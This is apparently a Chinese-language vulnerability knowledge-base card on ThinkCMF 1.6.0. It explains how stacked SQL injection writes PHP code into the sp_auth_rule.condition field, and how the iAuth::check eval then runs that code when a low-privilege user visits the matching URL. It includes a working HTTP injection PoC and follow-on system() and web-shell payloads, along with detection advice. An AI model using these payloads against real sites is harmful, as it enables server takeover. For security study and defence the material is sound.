---
id: web-php-rce-thinkcmf-iauth-condition-eval-auth-rule-sqli-write
title: ThinkCMF 1.6.0 / ThinkPHP 3 Auth 权限规则 condition 字段 eval 代码执行：SQL 注入写 sp_auth_rule.condition 为 1);phpinfo();die();//，低权限用户（uid≠1）访问对应 URL 触发
type: scenario
domain: web
path: web/php/rce
technique: thinkcmf-iauth-condition-eval-auth-rule
affected_versions: ThinkCMF 1.6.0
tags:
- php
- rce
- thinkcmf
- thinkphp
- eval
- auth-rule
- condition
- sql-injection
- low-privilege
- code-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1395
  verified_at: '2026-12-19T20:59:08+08:00'
  notes: 已对照原文与图 04/05/09-14/16-18 核对：AdminbaseController::_initialize→check_access→sp_auth_check→iAuth::check 触发链、uid==1 直返、condition eval 与 preg_replace 源码、低权限角色 2 含 portal/adminpage/add、phpinfo 5.4.45 输出均一致；已把 preg_replace 正则引文更正为与截图一致（KB 与草稿同步）；affected_versions ThinkCMF 1.6.0 保留；dedup top 候选均 related。
url: /docs/web/php/rce/web-php-rce-thinkcmf-iauth-condition-eval-auth-rule-sqli-write/
draft: false
kb_aliases:
- iAuth check condition eval
- ThinkCMF 权限验证 eval
- ThinkPHP Auth getAuthList condition
- sp_auth_rule condition 代码执行
- 权限规则附加条件 RCE
- auth_rule condition 注入
---

## 一句话结论

ThinkCMF 1.6.0 的鉴权类 `Common\Lib\iAuth::check()`（改写自 ThinkPHP 3 的 `Think\Auth::getAuthList`）在遍历角色可访问的 `sp_auth_rule` 规则时，对非空 `condition`（规则附加条件）做 `preg_replace` 后直接 `@(eval('$condition=('. $command .');'))`。当攻击者能通过 SQL 注入（如前台 dologin where exp 注入的堆叠 UPDATE）把某条规则的 `condition` 改成 `1);phpinfo();die();//`，登录一个 uid≠1 的低权限后台用户并访问该规则对应的 URL（如 `portal/adminpage/add`），鉴权流程即执行任意 PHP 代码。

## 原理

- **触发链**：Portal 等后台控制器继承 `AdminbaseController`；`_initialize()` 中 `if(isset($_SESSION['ADMIN_ID']))` 取当前用户，`if(!$this->check_access($id)){ $this->error("您没有访问权限！"); exit(); }`；`check_access($uid)` 里 `if($uid==1) return true;`，否则当 `MODULE_NAME.CONTROLLER_NAME.ACTION_NAME != "AdminIndexindex"` 时 `return sp_auth_check($uid)`；`sp_auth_check($uid,$name=null,$relation='or')` 实例化 `new \Common\Lib\iAuth()`，`$name` 为空时取 `strtolower(MODULE_NAME."/".CONTROLLER_NAME."/".ACTION_NAME)`，再 `return $iauth_obj->check($uid,$name,$relation)`。
- **iAuth::check**：`if(empty($uid)) return false; if($uid==1) return true;` 后把 `$name` 规范为数组；查 RoleUser join Role 得 `$groups`（role_id 列表），`in_array(1,$groups)` 直接 true、`empty($groups)` 返回 false；再 `AuthAccess join sp_auth_rule`（`a.role_name = b.name`）按 `a.role_id in $groups`、`b.name in $name` 选出被授权规则的 `condition,name`。
- **eval sink**：遍历每条 rule：`if(!empty($rule['condition'])){ $user=$this->getUserInfo($uid); $command=preg_replace('/\{(\w*?)\}/','$user[\'\\1\']',$rule['condition']); @(eval('$condition=('. $command .');')); if($condition){ $list[]=strtolower($rule['name']); } } else { $list[]=strtolower($rule['name']); }`。condition 为空直接放行；非空则把表字段当 PHP 表达式执行。
- **为什么能注入**：condition 完全来自数据库 `sp_auth_rule.condition`（后台“规则附加条件”字段，安装时默认 NULL）。eval 的上下文是 `$condition=(<condition>);`，把条件写成 `1);phpinfo();die();//` 闭合括号即可执行任意代码并终止；`//` 注释掉尾部 `);`。
- **为什么需要低权限用户**：`uid==1`（超级管理员 id）在 `check_access` 与 `iAuth::check` 两处都直接 `return true`，不走 eval；低权限用户（有角色且角色被授予该 rule，如角色 2 被勾选“内容管理”并包含 `portal/adminpage/add`）才会走到 AuthAccess/AuthRule 的 join 遍历。
- **ThinkPHP 3 同源**：`simplewind\Core\Library\Think\Auth.class.php` 的 `getAuthList()` 为 `$rules = M()->table($this->_config['AUTH_RULE'])->where($map)->field('condition,name')->select();` + 同样的 `preg_replace('/\{(\w*?)\}/','$user[\'\\1\']',$rule['condition'])` 与 `@(eval('$condition=('. $command .');'))`。因此凡是 ThinkPHP 3 项目用 Auth 类鉴权、且存在任意 SQL 注入，都可尝试写 AUTH_RULE 表的 condition 字段拿 RCE。
- **成立根因**：“规则附加条件”的设计把数据库可控文本直接送进 eval，而该表可被 SQL 注入改写。

## 触发条件

- ThinkCMF 1.6.0（或使用 ThinkPHP 3 Auth 类且 permission condition 未净化）。
- 存在 SQL 注入能 UPDATE `sp_auth_rule.condition`（本链来自前台 dologin 的 where exp 堆叠注入；其它注入点亦可）。
- 有一个 uid≠1 的低权限后台账号，其角色被授权访问目标 rule 对应的 URL（存在 sp_auth_access 记录）。
- 访问的 URL 不是 `admin/index/index`（该名走 else 直接放行）。

## 利用步骤

1. 通过注入点写 `sp_auth_rule`：如前台登录注入 `where[id][1]=in (1);update sp_auth_rule set condition='1);phpinfo();die();//' where id=30#`（id=30 对应 `portal/adminpage/add`）。
2. 登录低权限用户（角色已含该规则，如“内容管理”下的 `portal/adminpage/add`）。
3. 访问 `http://target/index.php?g=Portal&m=AdminPage&a=add` → `phpinfo()` 执行，证明代码执行。
4. 将 payload 换成写 shell / 命令执行：condition 形如 `1);system($_GET[1]);die();//` 或 `1);file_put_contents('<webroot>/shell.php','<?php ...');die();//`。
5. 清理 condition，恢复原值。

## PoC

```http
# 1) 通过前台登录注入写入 condition（堆叠 UPDATE）
POST /index.php?g=user&m=login&a=dologin HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin&password=1234&verify=6871&terms=1&where[id][0]=exp&where[id][1]=in (1);update sp_auth_rule set condition='1);phpinfo();die();//' where id=30#
```

```text
# 2) 低权限用户登录后台后访问
GET /index.php?g=Portal&m=AdminPage&a=add HTTP/1.1
→ 页面输出 phpinfo()（PHP 5.4.45），证明 condition 被 eval 执行
```

```php
// iAuth::check 关键代码（ThinkCMF 1.6.0 Common\Lib\iAuth）
$command = preg_replace('/\{(\w*?)\}/', '$user[\'\\1\']', $rule['condition']);
@(eval('$condition=('. $command .');'));
```

## 变体与关联

- **变体**：condition 中可用 `{user_login}` 等 `{字段}` 占位符（被替换成 `$user` 数组元素）；payload 只需闭合 `$condition=(` 的括号并用 `//` 注释尾部。
- **变体**：ThinkPHP 3 `Think\Auth::getAuthList`（表名取 `AUTH_RULE` 配置）是同一 sink；TP3 项目用 Auth 鉴权 + 任意 SQL 注入都能按“写 condition → 低权限用户访问对应 URL”复现。
- **关联**：`web-php-rce-fastadmin-auth-rule-condition-code-injection-webshell` 是同类 sink 的后台 UI 直改版本（管理员在菜单规则里填裸函数触发）；本卡差异是 ThinkCMF 1.6.0 的低权限触发链 + 经 SQL 注入写 condition，且 eval 上下文为 `$condition=(...);` 需要闭括号。
- **关联**：`web-generic-sqli-thinkcmf16-login-extract-post-where-exp-stacked-update`（本链的前台注入入口）。
- **边界**：uid=1 不走 eval；`admin/index/index` 不鉴权；角色必须存在对应 sp_auth_access 记录才会查到该 rule；成功后 `die()` 会中断响应。

## 检测与防御

- 审计：搜索 `eval($condition`、`iAuth.class.php`、`Think\Auth::getAuthList`；鉴权逻辑不得对数据库字段 eval，condition 应改为受限 DSL/白名单或移除该功能。
- 数据库：应用账号对 `sp_auth_rule` 不应有写权限（安装后只读），condition 字段做长度/字符白名单。
- 检测：监控 `sp_auth_rule.condition` 被 UPDATE；非空 condition 含 `);`、`$`、函数调用；低权限账号访问后台时出现 `phpinfo`/`system` 输出；修复前台 SQL 注入入口。
